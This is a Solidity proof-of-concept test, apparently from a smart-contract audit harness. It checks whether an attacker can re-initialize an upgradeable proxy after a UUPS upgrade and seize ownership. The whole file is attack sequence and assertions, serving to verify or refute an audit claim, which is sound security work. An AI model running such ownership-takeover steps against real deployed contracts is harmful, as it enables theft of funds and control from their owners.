// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

contract Exploit_199_L08b2_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Admin (deployer/owner) performs a realistic UUPS upgrade to a fresh
        // BlueprintV5 implementation, the closest realistic variant of the
        // claimed "upgrade to BlueprintV6" precondition using in-scope code.
        BlueprintV5 newImpl = new BlueprintV5();
        blueprint.upgradeToAndCall(address(newImpl), "");

        // Attacker then tries to (re-)initialize through the proxy to claim
        // ownership, per the claim.
        vm.prank(attacker);
        bool ok;
        try blueprint.initialize() {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "initialize reverted even after upgrade: reinitializer(5) already consumed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
